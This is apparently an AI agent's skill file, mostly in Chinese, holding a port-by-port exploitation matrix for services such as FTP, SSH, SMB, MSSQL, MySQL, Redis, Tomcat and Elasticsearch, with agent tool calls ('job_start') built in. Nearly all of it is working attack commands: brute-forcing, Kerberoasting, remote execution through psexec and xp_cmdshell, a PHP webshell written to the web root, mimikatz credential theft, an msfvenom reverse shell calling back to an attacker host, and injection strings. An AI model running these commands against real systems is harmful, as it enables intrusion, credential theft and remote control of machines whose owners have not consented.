---
name: port-service-matrix
description: >-
  Comprehensive service exploitation matrix organized by port number. Covers 20+ common services with enumeration, exploitation, and post-exploitation techniques for each.
---

# 端口 / 服务利用矩阵

> [unauthorized-access-common-services](./SKILL.md) 的补充参考。按端口组织，便于在服务枚举期间快速分诊。
## 端口 21 — FTP

```bash
# 匿名登录
ftp TARGET
> anonymous / anonymous@

# 枚举
job_start(command="nmap -sV -p 21 --script=ftp-anon,ftp-bounce,ftp-syst TARGET", name="ftp-enum")   # RAPIER: 后台扫描，结果用 job_output 取

# PUT 上传到 webroot（若可写且映射到 web 目录）
ftp TARGET
> put shell.php

# FTP bounce 扫描（用 FTP 服务器对内网主机做端口扫描）
job_start(command="nmap -Pn -b anonymous@FTP_SERVER INTERNAL_TARGET", name="ftp-bounce")   # RAPIER: 后台扫描
```

## 端口 22 — SSH

```bash
# 暴力破解
job_start(command="hydra -l root -P wordlist.txt ssh://TARGET", name="ssh-brute", timeout=300)   # RAPIER: 爆破用后台作业，避免墙钟丢弃
crackmapexec ssh TARGET -u users.txt -p passwords.txt

# 密钥复用（在别处找到私钥）
ssh -i found_key user@TARGET

# Agent 转发滥用
# 若在已攻陷主机上 SSH_AUTH_SOCK 已设置：
ssh-add -l    # 列出被转发的密钥
ssh -A user@NEXT_TARGET   # 用被转发的密钥跳板

# 用户名枚举（CVE-2018-15473）
python3 ssh_user_enum.py TARGET -u userlist.txt
```

## 端口 25 — SMTP

```bash
# 开放中继测试
job_start(command="nmap -p 25 --script smtp-open-relay TARGET", name="smtp-relay")   # RAPIER: 后台扫描

# 通过 VRFY/EXPN 枚举用户
smtp-user-enum -M VRFY -U users.txt -t TARGET
smtp-user-enum -M EXPN -U users.txt -t TARGET
smtp-user-enum -M RCPT -U users.txt -t TARGET -D domain.com

# 请求头注入
# 在邮件表单中：通过换行注入请求头
attacker@evil.com%0ACc:victim@target.com
```

## 端口 53 — DNS

```bash
# 区域传送
dig axfr @TARGET domain.com
host -l domain.com TARGET

# 子域爆破
job_start(command="gobuster dns -d domain.com -w subdomains.txt -r TARGET:53", name="dns-brute")   # RAPIER: 被动探测优先 passive_recon，主动爆破用后台作业
dnsenum --dnsserver TARGET domain.com

# DNS 重绑定
# 把攻击者域名在 ATTACKER_IP 与 INTERNAL_IP 之间轮换解析
# 绕过同源检查以访问内部服务
```

## 端口 80/443 — HTTP/HTTPS

参见 Web 应用测试相关技能：
- [sqli-sql-injection](../sqli-sql-injection/SKILL.md) 用于基于输入的注入攻击
- [authbypass-authentication-flaws](../authbypass-authentication-flaws/SKILL.md) 用于认证测试
- [path-traversal-lfi](../path-traversal-lfi/SKILL.md) 用于文件操作
- [recon-and-methodology](../recon-and-methodology/SKILL.md) 用于 Web 侦察

## 端口 88 — Kerberos

```bash
# AS-REP Roasting（无需预认证的账户）
GetNPUsers.py domain.com/ -usersfile users.txt -dc-ip TARGET -format hashcat
hashcat -m 18200 asrep_hashes.txt wordlist.txt

# Kerberoasting
GetUserSPNs.py domain.com/user:pass -dc-ip TARGET -request
hashcat -m 13100 tgs_hashes.txt wordlist.txt
```

完整的 Kerberos 攻击剧本参见 [active-directory-kerberos-attacks](../active-directory-kerberos-attacks/SKILL.md)。

## 端口 110/143 — POP3/IMAP

```bash
# 暴力破解
job_start(command="hydra -l user -P wordlist.txt pop3://TARGET", name="pop3-brute", timeout=300)   # RAPIER: 后台爆破
job_start(command="hydra -l user -P wordlist.txt imap://TARGET", name="imap-brute", timeout=300)   # RAPIER: 后台爆破

# 手工 POP3 登录
nc TARGET 110
> USER admin
> PASS password
> LIST
> RETR 1
```

## 端口 135 — MSRPC

```bash
# 端点枚举
rpcdump.py TARGET
rpcmap.py 'ncacn_ip_tcp:TARGET'

# 通过 DCOM 远程执行
dcomexec.py domain/user:pass@TARGET 'whoami'

# IOXIDResolver — 网卡接口枚举
IOXIDResolver.py -t TARGET
```

## 端口 139/445 — SMB

```bash
# 空会话枚举
smbclient -L //TARGET -N
enum4linux -a TARGET
crackmapexec smb TARGET -u '' -p '' --shares

# 带凭据枚举共享
smbmap -H TARGET -u user -p pass
crackmapexec smb TARGET -u user -p pass --shares

# EternalBlue（MS17-010）
job_start(command="nmap -p 445 --script smb-vuln-ms17-010 TARGET", name="smb-ms17-010")   # RAPIER: 后台扫描

# NTLM 中继（参见 network-protocol-attacks）
ntlmrelayx.py -tf targets.txt -smb2support

# PsExec / WMIExec / SMBExec
psexec.py domain/user:pass@TARGET
wmiexec.py domain/user:pass@TARGET
smbexec.py domain/user:pass@TARGET
```

## 端口 389/636 — LDAP

```bash
# 匿名绑定
ldapsearch -x -H ldap://TARGET -b "DC=domain,DC=com"

# Base DN 枚举
ldapsearch -x -H ldap://TARGET -s base namingcontexts

# 导出全部用户
ldapsearch -x -H ldap://TARGET -D "user@domain.com" -w pass -b "DC=domain,DC=com" "(objectClass=user)" sAMAccountName

# LDAP 注入
*)(uid=*))(|(uid=*
admin)(|(password=*
```

## 端口 1433 — MSSQL

```bash
# 暴力破解
job_start(command="hydra -l sa -P wordlist.txt mssql://TARGET", name="mssql-brute", timeout=300)   # RAPIER: 后台爆破
crackmapexec mssql TARGET -u users.txt -p passwords.txt

# xp_cmdshell
mssqlclient.py domain/user:pass@TARGET
SQL> enable_xp_cmdshell
SQL> xp_cmdshell whoami

# 链接服务器 → 横向移动
SQL> SELECT * FROM openquery("LINKED_SERVER", 'select @@servername')
SQL> EXEC ('xp_cmdshell ''whoami''') AT [LINKED_SERVER]

# 凭据提取
SQL> SELECT name,password_hash FROM sys.sql_logins
```

## 端口 1521 — Oracle

```bash
# TNS 监听器枚举
tnscmd10g status -h TARGET
odat sidguesser -s TARGET    # 爆破 SID

# 默认 SID：XE、ORCL、ORCLCDB、PROD

# 操作系统命令执行（通过 Java）
odat java -s TARGET -d SID -U user -P pass --exec "whoami"

# 文件读写
odat utlfile -s TARGET -d SID -U user -P pass --getFile /etc passwd
```

## 端口 3306 — MySQL

```bash
# 暴力破解
job_start(command="hydra -l root -P wordlist.txt mysql://TARGET", name="mysql-brute", timeout=300)   # RAPIER: 后台爆破

# UDF 命令执行
mysql> SELECT * FROM mysql.func;   -- 检查已有的 UDF
# 上传 UDF 的 .so → CREATE FUNCTION sys_exec RETURNS integer SONAME 'udf.so';
# mysql> SELECT sys_exec('whoami');

# 文件读取
mysql> SELECT LOAD_FILE('/etc/passwd');

# 文件写入（INTO OUTFILE — 需要 FILE 权限）
mysql> SELECT '<?php system($_GET["cmd"]); ?>' INTO OUTFILE '/var/www/html/shell.php';
```

## 端口 3389 — RDP

```bash
# 暴力破解
job_start(command="hydra -l admin -P wordlist.txt rdp://TARGET", name="rdp-brute", timeout=300)   # RAPIER: 后台爆破
crowbar -b rdp -s TARGET/32 -u admin -C wordlist.txt

# BlueKeep（CVE-2019-0708）
job_start(command="nmap -p 3389 --script rdp-vuln-ms12-020 TARGET", name="rdp-ms12-020")   # RAPIER: 后台扫描

# 会话劫持（若在目标上已取得 SYSTEM）
query user
tscon SESSION_ID /dest:console   # 无需密码劫持（需要 SYSTEM）

# RDP 凭据窃取
mimikatz > ts::logonpasswords
```

## 端口 5432 — PostgreSQL

```bash
# 暴力破解
job_start(command="hydra -l postgres -P wordlist.txt postgres://TARGET", name="pg-brute", timeout=300)   # RAPIER: 后台爆破

# COPY 命令执行
psql -h TARGET -U postgres
postgres=# CREATE TABLE cmd_exec(cmd_output text);
postgres=# COPY cmd_exec FROM PROGRAM 'id';
postgres=# SELECT * FROM cmd_exec;

# 大对象文件读取
postgres=# SELECT lo_import('/etc/passwd');
postgres=# SELECT * FROM pg_largeobject;

# 扩展利用
postgres=# CREATE EXTENSION dblink;
```

## 端口 5985/5986 — WinRM

```bash
# Evil-WinRM
evil-winrm -i TARGET -u user -p pass
evil-winrm -i TARGET -u user -H NTLM_HASH

# PowerShell 远程
$cred = Get-Credential
Enter-PSSession -ComputerName TARGET -Credential $cred

# CrackMapExec
crackmapexec winrm TARGET -u user -p pass -x 'whoami'
```

## 端口 6379 — Redis

完整的 Redis 利用方法（写 SSH 公钥、crontab、webshell、主从复制 RCE）参见 [unauthorized-access-common-services SKILL.md §2](./SKILL.md)。

```bash
# 快速检查
redis-cli -h TARGET ping
redis-cli -h TARGET INFO keyspace

# 加载模块 RCE
redis-cli -h TARGET MODULE LOAD /path/to/evil.so
redis-cli -h TARGET system.exec "id"
```

## 端口 8080 — Tomcat / Jenkins

```bash
# Tomcat 默认凭据
# admin:admin、tomcat:tomcat、admin:password、manager:manager
curl -u tomcat:tomcat http://TARGET:8080/manager/html

# 部署 WAR 实现 RCE
msfvenom -p java/jsp_shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f war -o shell.war
curl -u tomcat:tomcat --upload-file shell.war http://TARGET:8080/manager/text/deploy?path=/shell

# Jenkins Groovy 控制台（/script）
def cmd = "whoami".execute()
println cmd.text
```

## 端口 9200 — Elasticsearch

```bash
# 检查是否无认证
curl http://TARGET:9200/
curl http://TARGET:9200/_cat/indices?v

# 导出全部数据
curl http://TARGET:9200/_search?pretty&size=1000

# 脚本执行（若已开启）
curl -X POST http://TARGET:9200/_search -H 'Content-Type: application/json' -d'
{"query":{"match_all":{}},"script_fields":{"cmd":{"script":"Runtime.getRuntime().exec(\"id\")"}}}'
```

## 端口 27017 — MongoDB

```bash
# 检查是否无认证
mongosh --host TARGET
> show dbs
> use admin
> db.getUsers()

# 导出全部集合
mongodump --host TARGET --out /tmp/mongodump/

# 通过 SSRF 访问管理 API（MongoDB Atlas / Ops Manager）
# 内部 REST API 可能允许创建用户或修改配置
```
